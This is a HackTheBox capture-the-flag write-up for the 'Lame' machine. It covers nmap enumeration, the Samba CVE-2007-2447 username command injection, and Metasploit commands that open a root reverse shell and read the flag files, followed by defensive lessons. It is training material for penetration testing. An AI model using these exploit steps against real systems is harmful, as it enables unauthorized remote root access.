# Lame — Samba CVE-2007-2447

**Platform:** HackTheBox  
**OS:** Linux (Ubuntu 8.04)  
**Difficulty:** Easy  
**CVE:** CVE-2007-2447  
**Access:** root

---

## 1. Enumeration

```bash
nmap -sV 10.10.10.3
```

Open ports:
- 21 — vsftpd 2.3.4
- 22 — OpenSSH 4.7p1
- 139/445 — **Samba 3.0.20** ⚠️
- 3632 — distccd

Samba 3.0.20 immediately flagged as vulnerable to CVE-2007-2447.

---

## 2. Vulnerability

Samba 3.0.20–3.0.25rc3 passes the username field to `/bin/sh` without sanitization. Injecting shell metacharacters triggers arbitrary command execution as the Samba daemon — which runs as **root**.

---

## 3. Exploitation

```bash
msfconsole
use exploit/multi/samba/usermap_script
set RHOSTS 10.10.10.3
set LHOST tun0
run
```

Reverse shell established. Upgraded to interactive shell:

```bash
/bin/bash -i
```

---

## 4. Privilege Escalation

Not required — Samba runs as root directly.

```bash
whoami → root
```

---

## 5. Flags

```bash
cat /home/makis/user.txt
cat /root/root.txt
```

---

## 6. Lessons Learned

- Outdated software = critical risk. Samba 3.0.20 from 2004 should never be in production
- Input passed to shell interpreters must always be sanitized
- Never run services as root — principle of least privilege
- Always check SMB versions during enumeration
